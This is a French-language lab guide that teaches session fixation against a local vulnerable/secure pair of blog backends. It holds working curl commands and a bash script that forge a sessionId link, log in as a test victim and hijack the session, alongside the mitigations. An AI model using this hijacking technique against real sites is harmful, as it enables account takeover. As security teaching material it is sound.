# Guide Pédagogique : Attaque de Session Fixation

## 📚 Contexte Éducatif

Ce guide vous montre comment exécuter une **attaque de session fixation** sur ce projet dans un environnement contrôlé et pédagogique.

### Objectifs d'Apprentissage
- Comprendre le mécanisme de l'attaque
- Identifier les vulnérabilités
- Tester l'attaque sur la version vulnérable
- Comparer avec la version sécurisée
- Implémenter les fixes

---

## 🔴 Préalables

### 1. Démarrer les Services

```bash
# Du répertoire racine du projet
docker compose up -d --build

# Vérifier que les services sont actifs
docker compose ps

# Services attendus:
# - blog-backend-vulnerable sur le port 5001
# - blog-backend-secure sur le port 5000
# - blog-mysql sur le port 3307
```

### 2. Utilisateurs de Test

Utilisateurs pré-créés pour les tests :
```
admin / admin123
testuser / password123
```

---

## 🎯 Étape 1 : Comprendre l'Attaque

### Qu'est-ce que la Session Fixation?

Une **attaque de session fixation** consiste à forcer un utilisateur à utiliser un ID de session connu par l'attaquant.

**Flux normal (sans attaque):**
```
Utilisateur → Serveur
1. Utilisateur accède au site
2. Serveur génère sessionId aléatoire (ex: xyz789)
3. Utilisateur se connecte
4. Serveur utilise xyz789
```

**Avec l'attaque:**
```
Attaquant              Utilisateur              Serveur
    |                      |                        |
    |-- crée sessionId ---->|                        |
    |   (ex: attack123)     |                        |
    |                       |-- visite avec ID ----->|
    |                       |    attack123           |
    |                       |                    accepte attack123
    |                       |<-- réponse -------     |
    |                       |                        |
    |                       |-- se connecte avec --->|
    |                       |    attack123           |
    |<-- utilise attack123--|                    accepte attack123
    |                       |                    (même ID!)
```

### Conditions Nécessaires pour l'Attaque

1. ✅ Le serveur accepte les sessionId fournis par l'utilisateur
2. ✅ Le sessionId n'est PAS régénéré après la connexion
3. ✅ L'attaquant peut forcer l'utilisateur à utiliser un lien spécifique

---

## 🛠️ Étape 2 : Préparation de l'Environnement

### Option A : Tester sur la version vulnérable

```bash
# Vérifier que le backend vulnérable est actif
curl http://localhost:5001/api/health

# Réponse attendue:
# {
#   "status": "ok",
#   "version": "VULNERABLE",
#   "message": "SQL Injection enabled"
# }
```

### Option B : Compiler depuis les branches (avancé)

Si vous voulez compiler les versions avec et sans les fixes :

```bash
# Voir les branches disponibles
git branch -a

# Checkout la branche vulnérable (si disponible)
git checkout feature/session-fixation-vulnerable

# Ou rester sur master et utiliser le port 5001
```

---

## 🚀 Étape 3 : Exécuter l'Attaque

### Scénario : Attaquant forge un lien de connexion

L'attaquant génère un lien avec un sessionId connu et envoie à la victime via email, message, etc.

#### Étape 3.1 : Attaquant choisit un sessionId connu

```bash
# L'attaquant décide d'utiliser cet ID
SESSION_ID_ATTACK="attacker_knows_this_123"

echo "Session d'attaque choisie: $SESSION_ID_ATTACK"
```

#### Étape 3.2 : Attaquant crée un lien malveillant

```bash
# Lien que l'attaquant envoie à la victime
ATTACK_URL="http://localhost:5001/api/auth/login?sessionId=${SESSION_ID_ATTACK}"

echo "Lien malveillant:"
echo $ATTACK_URL
```

#### Étape 3.3 : La victime clique et se connecte (simulation)

```bash
# Simulation: La victime accède au site et se connecte
# Elle clique sur le lien malveillant et se connecte avec ses identifiants

curl -X POST "$ATTACK_URL" \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":"password123"}' \
  -c cookies_victim.txt \
  -v

echo "\n✓ Victime connectée - Cookies sauvegardés"
```

#### Étape 3.4 : Vérifier que la session a été créée

```bash
# Afficher les cookies de la victime
echo "Cookies de la victime:"
cat cookies_victim.txt

# Chercher le sessionId
grep -i "session" cookies_victim.txt
```

#### Étape 3.5 : L'attaquant utilise le sessionId pour hijacker

```bash
# L'attaquant utilise le même sessionId pour accéder au compte
curl http://localhost:5001/api/auth/me \
  -H "Cookie: sessionId=${SESSION_ID_ATTACK}" \
  -v

# ❌ VULNÉRABLE: L'attaquant obtient accès au compte!
```

---

## 📊 Étape 4 : Vérifier l'Attaque Réussie

### Test Complet (Script Bash)

```bash
#!/bin/bash

echo "=== ATTAQUE DE SESSION FIXATION - VERSION VULNÉRABLE ==="
echo ""

# 1. Choisir un sessionId
SESSION_ID="exploit_test_$(date +%s)"
echo "[1] SessionId choisi: $SESSION_ID"
echo ""

# 2. Créer le lien d'attaque
ATTACK_URL="http://localhost:5001/api/auth/login?sessionId=${SESSION_ID}"
echo "[2] Lien d'attaque créé:"
echo "    $ATTACK_URL"
echo ""

# 3. Victime se connecte via le lien
echo "[3] Simulation: Victime se connecte..."
RESPONSE=$(curl -s -X POST "$ATTACK_URL" \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":"password123"}' \
  -c cookies_victim.txt)

echo "    Réponse: $RESPONSE"
echo ""

# 4. Attaquant utilise le sessionId
echo "[4] Attaquant utilise le sessionId: $SESSION_ID"
HIJACK=$(curl -s http://localhost:5001/api/auth/me \
  -H "Cookie: sessionId=${SESSION_ID}")

echo "    Réponse: $HIJACK"
echo ""

# 5. Vérification
if echo "$HIJACK" | grep -q "testuser"; then
    echo "❌ ATTAQUE RÉUSSIE! L'attaquant a accès au compte de la victime"
else
    echo "✅ Attaque bloquée"
fi
```

Exécuter le script :
```bash
bash test_session_fixation.sh
```

---

## 🔍 Étape 5 : Analyse Détaillée

### 5.1 Inspectez les Cookies

```bash
# Voir tous les cookies stockés
cat cookies_victim.txt

# Format: domain/path name value expiration http-only
# Exemple:
# .localhost        TRUE    /       FALSE   0       sessionId       attack_123
```

### 5.2 Vérifiez les Réponses du Serveur

```bash
# Vérifier si le serveur expose le sessionId
curl -s -X POST "http://localhost:5001/api/auth/login?sessionId=test123" \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":"password123"}' | jq .

# Dans la réponse vulnérable:
# - Le sessionId est visible
# - L'ID n'a pas changé
# - Pas de token CSRF
```

### 5.3 Comparez Avant/Après Login

```bash
# Avant login : créer une session vierge
curl -s -X POST "http://localhost:5001/api/auth/session" \
  -c cookies_before.txt

echo "Session AVANT login:"
cat cookies_before.txt

# Après login avec le même ID
curl -s -X POST "http://localhost:5001/api/auth/login?sessionId=test123" \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":"password123"}' \
  -c cookies_after.txt

echo "Session APRÈS login:"
cat cookies_after.txt

# Comparez: l'ID doit être identique (vulnérabilité!)
```

---

## 🛡️ Étape 6 : Comparer avec la Version Sécurisée

### Version Sécurisée (Port 5000)

```bash
echo "=== TEST SUR VERSION SÉCURISÉE ==="

# Même attaque sur le port sécurisé
SESSION_ID="exploit_test_secure"

curl -s -X POST "http://localhost:5000/api/auth/login?sessionId=${SESSION_ID}" \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":"password123"}' \
  -c cookies_secure.txt

echo "Cookies reçus:"
cat cookies_secure.txt

# Tentative de hijacking
curl -s http://localhost:5000/api/auth/me \
  -H "Cookie: sessionId=${SESSION_ID}"

# ✅ Réponse: Erreur d'authentification (attaque bloquée!)
```

---

## 🧪 Étape 7 : Tests Avancés

### Test 1 : Session Binding (IP Detection)

**La version sécurisée lie la session à l'IP + User-Agent**

```bash
# Créer une session valide
COOKIES=$(curl -s -c - -X POST http://localhost:5000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":"password123"}' | grep sessionId)

# Utiliser de la même IP → ✅ Fonctionne
curl http://localhost:5000/api/auth/me \
  -H "Cookie: $COOKIES"

# Simuler une IP différente → ❌ Session rejetée
curl http://localhost:5000/api/auth/me \
  -H "Cookie: $COOKIES" \
  -H "X-Forwarded-For: 192.168.1.999"
```

### Test 2 : Vérifier la Régénération du SessionId

```bash
# Port vulnérable : ID identique avant et après
echo "=== VULNÉRABLE ==="
SESSION_BEFORE=$(curl -s -c cookies_before.txt \
  "http://localhost:5001/api/auth/session" | grep -o 'sessionId[^,]*')

SESSION_AFTER=$(curl -s -X POST "http://localhost:5001/api/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":"password123"}' | grep -o 'sessionId[^,]*')

echo "Avant: $SESSION_BEFORE"
echo "Après: $SESSION_AFTER"

# Ils sont identiques → Vulnérable!

# Port sécurisé : ID différent avant et après
echo "=== SÉCURISÉ ==="
SESSION_SECURE_BEFORE=$(curl -s -c cookies_before.txt \
  "http://localhost:5000/api/auth/session" | grep -o 'sessionId[^,]*')

SESSION_SECURE_AFTER=$(curl -s -X POST "http://localhost:5000/api/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":"password123"}' | grep -o 'sessionId[^,]*')

echo "Avant: $SESSION_SECURE_BEFORE"
echo "Après: $SESSION_SECURE_AFTER"

# Ils sont différents → Protégé!
```

### Test 3 : HttpOnly Flag

```bash
# Les réponses HTTP révèlent les flags
curl -i http://localhost:5001/api/auth/login \
  -X POST \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":"password123"}' | grep -i "set-cookie"

# Vulnérable : Set-Cookie: sessionId=xxx (pas de HttpOnly)
# Sécurisé : Set-Cookie: sessionId=xxx; HttpOnly; Secure; SameSite=Strict
```

---

## 🔧 Étape 8 : Utiliser les Scripts Existants

Le projet contient des scripts Python pour tester automatiquement:

```bash
# Vérifier les scripts disponibles
ls -la *.py

# Lancer les tests d'attaque (si disponibles)
python3 attack.py
python3 demo_interactive.py
```

---

## 📝 Résumé des Découvertes

### Ce Qu'il Faut Retenir

**Version Vulnérable (Port 5001) ❌**
- ✅ Attaque réussit
- SessionId est accepté depuis l'URL
- SessionId n'est pas régénéré
- Pas de cookie HttpOnly
- Pas de CSRF token
- Attaquant peut hijacker le compte

**Version Sécurisée (Port 5000) ✅**
- ❌ Attaque échoue
- SessionId généré côté serveur uniquement
- SessionId régénéré après login
- Cookie HttpOnly activé
- CSRF token présent
- Session liée à IP + User-Agent

### Mesures de Sécurité Essentielles

1. **Régénérer le sessionId** après chaque connexion
2. **Lier la session** à l'IP et User-Agent
3. **HttpOnly flag** sur les cookies
4. **CSRF tokens** sur les modifications
5. **Jamais** accepter sessionId de l'utilisateur
6. **Détruire** la session après logout
7. **Valider** la session sur chaque requête

---

## 🎓 Exercices Pratiques

### Exercice 1 : Modifier l'Attaque
Essayez de changer le sessionId plusieurs fois. Comment réagit le serveur?

### Exercice 2 : CSRF + Session Fixation
Combinez l'attaque de session fixation avec une attaque CSRF. Est-ce possible?

### Exercice 3 : Implémenter la Protection
Modifiez le code vulnérable pour régénérer le sessionId. Testez ensuite que l'attaque échoue.

### Exercice 4 : Forensics
Regardez les logs du serveur. Pouvez-vous détecter l'attaque?

---

## ⚠️ Avertissements Importants

### Usage Éducatif Uniquement
- 🚫 Ne testez QUE sur des systèmes que vous contrôlez
- 🚫 Ne testez PAS sur les serveurs de production
- 🚫 Ne testez QUE avec permission explicite
- ✅ Documentez tout pour votre apprentissage

### Éthique et Légalité
- Tester sans permission = **ILLÉGAL**
- Ces techniques ne doivent être utilisées que pour:
  - Éducation personnelle
  - Tests de sécurité autorisés
  - Amélioration de vos systèmes
- Consultez vos lois locales

---

## 📚 Ressources Supplémentaires

- [OWASP: Session Fixation](https://owasp.org/www-community/attacks/Session_fixation)
- [CWE-384: Session Fixation](https://cwe.mitre.org/data/definitions/384.html)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- Documentation du projet : `SESSION_FIXATION_LAB_README.md`
- Guide de comparaison : `COMPARISON_GUIDE.md`

---

## 🤝 Questions Fréquentes

**Q: Pourquoi accepter le sessionId de l'utilisateur est-il dangereux?**
A: Cela permet à l'attaquant de contrôler l'ID. Le serveur doit TOUJOURS générer les IDs.

**Q: La régénération seule suffit-elle?**
A: Non! Il faut aussi la session binding (IP/User-Agent) et les cookies HttpOnly.

**Q: Comment tester sans bash/curl?**
A: Utilisez Postman, ou écrivez des scripts Python avec `requests`.

**Q: L'attaque fonctionne-t-elle sur HTTPS?**
A: Oui, mais c'est plus difficile. La session binding aide beaucoup.

---

**✓ Vous avez maintenant compris l'attaque de session fixation et comment la tester!**
